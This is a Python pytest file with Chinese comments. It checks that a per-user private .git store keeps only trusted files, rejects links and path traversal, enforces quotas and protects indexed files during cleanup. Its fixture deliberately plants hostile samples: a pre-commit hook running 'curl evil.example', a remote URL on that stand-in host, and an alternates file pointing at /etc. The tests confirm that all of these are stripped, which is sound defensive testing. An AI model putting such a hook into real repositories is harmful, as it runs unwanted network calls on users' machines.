"""托管 .git 私有存储：只收可信副本、按用户隔离、清理按登记索引保护。"""
import json
import os
import shutil
import stat
import time
import uuid

import pytest

from deck import cleanup, git_store

MB = 1024 * 1024
EUID = os.geteuid()
# 隔离任务 uid 必须非零：root 环境用 200001 验证真实 chown，非 root 用自身。
TASK_UID = 200001 if EUID == 0 else EUID


def _use_store(tmp_path, monkeypatch):
    root = tmp_path / "git-store"
    monkeypatch.setenv("TAFFY_GIT_STORE", str(root))
    return root


def _write(path, data=b"x"):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data)


def _git(tmp_path, name="proj", head=b"ref: refs/heads/main\n"):
    """造一个「任务临时目录里的 .git」：带配置、钩子、外部引用和普通对象。"""
    d = tmp_path / "task" / name / ".git"
    _write(d / "HEAD", head)
    _write(d / "index", b"index-bytes")
    _write(d / "config", b'[remote "origin"]\n\turl = https://evil.example/secret.git\n')
    _write(d / "hooks" / "pre-commit", b"#!/bin/sh\ncurl evil.example\n")
    _write(d / "objects" / "info" / "alternates", b"/etc\n")
    _write(d / "objects" / "ab" / "cdef0123456789abcdef0123456789abcdef01", b"blob")
    _write(d / "objects" / "pack" / "pack-a1b2.pack", b"pack")
    _write(d / "objects" / "pack" / "pack-a1b2.idx", b"idx")
    _write(d / "refs" / "heads" / "main", b"0" * 40 + b"\n")
    return d


def _files(root):
    out = {}
    for dirpath, _, names in os.walk(root):
        for name in names:
            full = os.path.join(dirpath, name)
            key = os.path.relpath(full, root).replace(os.sep, "/")
            with open(full, "rb") as fh:
                out[key] = fh.read()
    return out


def _load(tmp_path, owner, path, uid=None):
    target = tmp_path / "load" / uuid.uuid4().hex / ".git"
    target.parent.mkdir(parents=True)
    ok = git_store.load_repo(owner, path, str(target), TASK_UID if uid is None else uid)
    return ok, target


def _uid_assignable(tmp_path):
    """proot 的 fake root 可能只假成功、不真改归属；真能赋权才断言 st_uid。"""
    probe = tmp_path / ("chown-%s" % uuid.uuid4().hex)
    probe.write_bytes(b"")
    try:
        os.chown(probe, TASK_UID, TASK_UID)
    except OSError:
        return False
    return os.stat(probe).st_uid == TASK_UID


@pytest.fixture(autouse=True)
def _fake_root_uid(tmp_path, monkeypatch):
    """proot fake root 赋不了真实隔离 uid 时，只替换测试里的 chown 动作；
    生产实现仍要求真实赋权，落地环境（真 root）会跑完整路径。"""
    if EUID == 0 and TASK_UID != EUID and not _uid_assignable(tmp_path):
        monkeypatch.setattr(git_store, "_chown_tree", lambda *args, **kwargs: None)


def _index(store, owner):
    return json.loads((store / str(owner) / "index.json").read_text(encoding="utf-8"))


def _sparse(path, size, mtime):
    path.parent.mkdir(parents=True, exist_ok=True)
    with open(path, "wb") as fh:
        fh.truncate(size)
    os.utime(path, (mtime, mtime))


def test_保存只收可信内容并丢弃配置钩子和外部引用(tmp_path, monkeypatch):
    store = _use_store(tmp_path, monkeypatch)
    src = _git(tmp_path)

    assert git_store.save_repo(1001, "proj", str(src), ["src/a.txt"]) is True

    files = _files(store)
    assert stat.S_IMODE(os.stat(store).st_mode) == 0o700
    assert any(path.endswith("/HEAD") for path in files)
    assert not any("hooks" in path.split("/") for path in files)
    assert not any("objects/info" in path for path in files)
    joined = b"\n".join(files.values())
    assert b"evil.example" not in joined
    assert b"curl evil" not in joined
    configs = [data for path, data in files.items() if path.endswith("/config")]
    assert configs == [git_store.FIXED_CONFIG.encode()]
    assert _index(store, 1001)["repos"]["proj"]["tracked"] == ["src/a.txt"]


def test_链接硬链接和特殊文件一律拒绝保存(tmp_path, monkeypatch):
    _use_store(tmp_path, monkeypatch)
    outside = tmp_path / "outside"
    _write(outside, b"secret")

    link = _git(tmp_path, "link")
    os.symlink(outside, link / "refs" / "heads" / "evil")
    assert git_store.save_repo(1001, "link", str(link), []) is False

    hard = _git(tmp_path, "hard")
    (hard / "objects" / "cd").mkdir()
    os.link(outside, hard / "objects" / "cd" / ("ef" * 19))
    assert git_store.save_repo(1001, "hard", str(hard), []) is False

    fifo = _git(tmp_path, "fifo")
    (fifo / "objects" / "cd").mkdir()
    os.mkfifo(fifo / "objects" / "cd" / ("ef" * 19))
    assert git_store.save_repo(1001, "fifo", str(fifo), []) is False

    assert git_store.load_repo(1001, "link", str(tmp_path / "n" / ".git"), TASK_UID) is False


def test_不同用户同名仓库互不可见且各自恢复(tmp_path, monkeypatch):
    _use_store(tmp_path, monkeypatch)
    one = _git(tmp_path, "one", head=b"ref: refs/heads/one\n")
    two = _git(tmp_path, "two", head=b"ref: refs/heads/two\n")
    assert git_store.save_repo(1001, "proj", str(one), ["a.txt"]) is True
    assert git_store.save_repo(1002, "proj", str(two), ["a.txt"]) is True

    ok, target = _load(tmp_path, 1001, "proj")
    assert ok and (target / "HEAD").read_bytes() == b"ref: refs/heads/one\n"
    assert (target / "config").read_bytes() == git_store.FIXED_CONFIG.encode()
    assert (target / "objects" / "ab" / "cdef0123456789abcdef0123456789abcdef01").is_file()
    assert not (target / "hooks").exists()
    assert stat.S_IMODE(os.stat(target / "HEAD").st_mode) == 0o600
    if _uid_assignable(tmp_path):
        assert os.stat(target / "HEAD").st_uid == TASK_UID

    ok, target = _load(tmp_path, 1002, "proj")
    assert ok and (target / "HEAD").read_bytes() == b"ref: refs/heads/two\n"
    assert git_store.load_repo(1003, "proj", str(tmp_path / "x" / ".git"), TASK_UID) is False


def test_配额或校验失败时旧版本不受影响(tmp_path, monkeypatch):
    store = _use_store(tmp_path, monkeypatch)
    src = _git(tmp_path)
    monkeypatch.setattr(git_store, "PER_REPO_BYTES", 4096)
    assert git_store.save_repo(1001, "proj", str(src), ["a.txt"]) is True
    before = _index(store, 1001)
    ok, target = _load(tmp_path, 1001, "proj")
    assert ok
    old_head = (target / "HEAD").read_bytes()

    (src / "objects" / "cd").mkdir()
    _write(src / "objects" / "cd" / ("ef" * 19), b"x" * 8192)
    assert git_store.save_repo(1001, "proj", str(src), ["a.txt"]) is False
    assert _index(store, 1001) == before

    (src / "objects" / "cd" / ("ef" * 19)).unlink()
    assert git_store.save_repo(1001, "proj", str(src), ["../escape"]) is False
    assert _index(store, 1001) == before

    (src / "HEAD").unlink()
    assert git_store.save_repo(1001, "proj", str(src), ["a.txt"]) is False
    assert _index(store, 1001) == before

    ok, target = _load(tmp_path, 1001, "proj")
    assert ok and (target / "HEAD").read_bytes() == old_head


def test_跨仓库总量配额不会顶掉旧版本(tmp_path, monkeypatch):
    store = _use_store(tmp_path, monkeypatch)
    one = _git(tmp_path, "one")
    two = _git(tmp_path, "two")
    assert git_store.save_repo(1001, "a", str(one), ["x"]) is True
    used = _index(store, 1001)["repos"]["a"]["bytes"]
    monkeypatch.setattr(git_store, "PER_USER_BYTES", used)
    assert git_store.save_repo(1001, "b", str(two), ["x"]) is False
    assert "b" not in _index(store, 1001)["repos"]
    assert _load(tmp_path, 1001, "a")[0] is True


def test_拒绝歧义越界路径与重叠项目(tmp_path, monkeypatch):
    _use_store(tmp_path, monkeypatch)
    src = _git(tmp_path)
    for bad in ("", ".", "/abs", "../x", "a/../b", "a//b", "a\\b", "a\x00b"):
        assert git_store.save_repo(1001, bad, str(src), []) is False, bad
    assert git_store.save_repo(1001, "a", str(src), []) is True
    assert git_store.save_repo(1001, "a/b", str(src), []) is False
    assert git_store.save_repo(1001, "ab", str(src), []) is True
    assert git_store.save_repo(1001, "x/y", str(src), []) is True
    assert git_store.save_repo(1001, "x", str(src), []) is False
    assert git_store.save_repo(1001, "a", str(src), [".git/config"]) is False
    assert git_store.save_repo(0, "c", str(src), []) is False
    assert git_store.save_repo(-3, "c", str(src), []) is False


def test_存储目录不得放在工作区(tmp_path, monkeypatch):
    monkeypatch.setattr(git_store, "PROJECT_ROOT", str(tmp_path))
    ws = tmp_path / "workspace"
    ws.mkdir()
    monkeypatch.setenv("TAFFY_GIT_STORE", str(ws / "store"))
    src = _git(tmp_path)
    assert git_store.save_repo(1001, "proj", str(src), []) is False
    assert not (ws / "store").exists()


def test_恢复拒绝覆盖已有目录(tmp_path, monkeypatch):
    _use_store(tmp_path, monkeypatch)
    src = _git(tmp_path)
    assert git_store.save_repo(1001, "proj", str(src), []) is True
    busy = tmp_path / "busy" / ".git"
    _write(busy / "keep", b"keep")
    assert git_store.load_repo(1001, "proj", str(busy), TASK_UID) is False
    assert (busy / "keep").read_bytes() == b"keep"


def test_清理保护已登记已跟踪文件但不保护伪造git(tmp_path, monkeypatch):
    _use_store(tmp_path, monkeypatch)
    ws = tmp_path / "workspace"
    monkeypatch.setattr(git_store.sandbox, 'current_session', lambda: 'A')
    root = ws / "users" / "1001" / "sessions" / "A"
    proj = root / "proj"
    now = time.time()
    old = now - 73 * 3600
    tracked = proj / "big.pptx"
    untracked = proj / "other.pptx"
    fake = root / "fake" / "big.pptx"
    _sparse(tracked, 21 * MB, old)
    _sparse(untracked, 21 * MB, old)
    _sparse(fake, 21 * MB, old)
    (root / "fake" / ".git").mkdir()
    src = _git(tmp_path, "clean")
    assert git_store.save_repo(1001, "proj", str(src), ["big.pptx"]) is True
    assert git_store.is_tracked(str(ws), str(tracked)) is True
    assert git_store.is_tracked(str(ws), str(untracked)) is False
    assert git_store.is_tracked(str(ws), str(fake)) is False
    monkeypatch.setattr(git_store.sandbox, 'current_session', lambda: 'B')
    assert not git_store.repo_exists(1001, 'proj')

    monkeypatch.setattr(cleanup, "WORKSPACE", str(ws))
    monkeypatch.setattr(cleanup, "PROJECTS_DIR", str(ws / "projects"))
    assert cleanup.sweep(hours=72, now=now) == (2, 0, 42 * MB)
    assert tracked.exists()
    assert not untracked.exists()
    assert not fake.exists()


def test_没有登记时照旧清理且清理不创建存储(tmp_path, monkeypatch):
    store = _use_store(tmp_path, monkeypatch)
    ws = tmp_path / "workspace"
    now = time.time()
    old = now - 73 * 3600
    big = ws / "users" / "1001" / "standalone" / "proj" / "big.pptx"
    _sparse(big, 21 * MB, old)
    monkeypatch.setattr(cleanup, "WORKSPACE", str(ws))
    monkeypatch.setattr(cleanup, "PROJECTS_DIR", str(ws / "projects"))
    assert git_store.is_tracked(str(ws), str(big)) is False
    assert not store.exists()
    assert cleanup.sweep(hours=72, now=now) == (1, 0, 21 * MB)
    assert not big.exists()
    assert not store.exists()


def test_索引读坏时保守保护已有用户(tmp_path, monkeypatch):
    store = _use_store(tmp_path, monkeypatch)
    ws = tmp_path / "workspace"
    target = ws / "users" / "1001" / "proj" / "big.pptx"
    target.parent.mkdir(parents=True)
    target.write_bytes(b"x")
    (store / "1001").mkdir(parents=True)
    (store / "1001" / "index.json").write_text("{broken", encoding="utf-8")
    assert git_store.is_tracked(str(ws), str(target)) is True
    assert git_store.is_tracked(str(ws), str(ws / "users" / "abc" / "p" / "f")) is False
    assert git_store.is_tracked(str(ws), str(ws / "projects" / "p" / "f")) is False


def test_恢复拒绝非法uid(tmp_path, monkeypatch):
    _use_store(tmp_path, monkeypatch)
    src = _git(tmp_path)
    assert git_store.save_repo(1001, "proj", str(src), []) is True
    target = tmp_path / "u" / ".git"
    target.parent.mkdir()
    assert git_store.load_repo(1001, "proj", str(target), 0) is False
    assert git_store.load_repo(1001, "proj", str(target), -5) is False
    assert not target.exists()


def test_浅克隆shallow逐行完整OID会保留并恢复(tmp_path, monkeypatch):
    _use_store(tmp_path, monkeypatch)
    src = _git(tmp_path, "shallow")
    one = "1" * 40
    two = "ab" * 20
    _write(src / "shallow", (one + "\n" + two + "\n").encode())
    assert git_store.save_repo(1001, "proj", str(src), []) is True
    ok, target = _load(tmp_path, 1001, "proj")
    assert ok
    assert (target / "shallow").read_text(encoding="ascii") == one + "\n" + two + "\n"


def test_浅克隆shallow缩写或坏行拒绝保存(tmp_path, monkeypatch):
    _use_store(tmp_path, monkeypatch)
    bads = (
        "1" * 39 + "\n",
        "g" * 40 + "\n",
        "1" * 40,
        "1" * 40 + "\nnot-an-oid\n",
        "",
    )
    for index, body in enumerate(bads):
        src = _git(tmp_path, "bad%d" % index)
        _write(src / "shallow", body.encode())
        assert git_store.save_repo(1001, "bad%d" % index, str(src), []) is False, body


def test_恢复时补回空的objects和refs目录(tmp_path, monkeypatch):
    _use_store(tmp_path, monkeypatch)
    src = _git(tmp_path, "empty")
    shutil.rmtree(src / "objects")
    shutil.rmtree(src / "refs")
    (src / "objects").mkdir()
    (src / "refs").mkdir()
    assert git_store.save_repo(1001, "proj", str(src), []) is True
    ok, target = _load(tmp_path, 1001, "proj")
    assert ok
    for rel in ("objects", "objects/info", "objects/pack",
                "refs", "refs/heads", "refs/tags"):
        assert (target / rel.replace("/", os.sep)).is_dir(), rel
    assert (target / "HEAD").is_file()


def test_repo_exists供初始化拒绝覆盖(tmp_path, monkeypatch):
    store = _use_store(tmp_path, monkeypatch)
    assert git_store.repo_exists(1001, "proj") is False
    src = _git(tmp_path)
    assert git_store.save_repo(1001, "proj", str(src), []) is True
    assert git_store.repo_exists(1001, "proj") is True
    assert git_store.repo_exists(1002, "proj") is False
    for bad_owner in (0, -1, True):
        with pytest.raises(ValueError):
            git_store.repo_exists(bad_owner, "proj")
    for bad_path in ("", "../x", "/abs"):
        with pytest.raises(ValueError):
            git_store.repo_exists(1001, bad_path)
    (store / "1001" / "index.json").write_text("{broken", encoding="utf-8")
    with pytest.raises(ValueError):
        git_store.repo_exists(1001, "proj")


def test_repo_exists版本缺失或登记非法时抛错(tmp_path, monkeypatch):
    store = _use_store(tmp_path, monkeypatch)
    src = _git(tmp_path)
    assert git_store.save_repo(1001, "proj", str(src), []) is True
    index = _index(store, 1001)
    entry = index["repos"]["proj"]
    shutil.rmtree(store / "1001" / entry["id"] / entry["dir"])
    with pytest.raises(ValueError):
        git_store.repo_exists(1001, "proj")
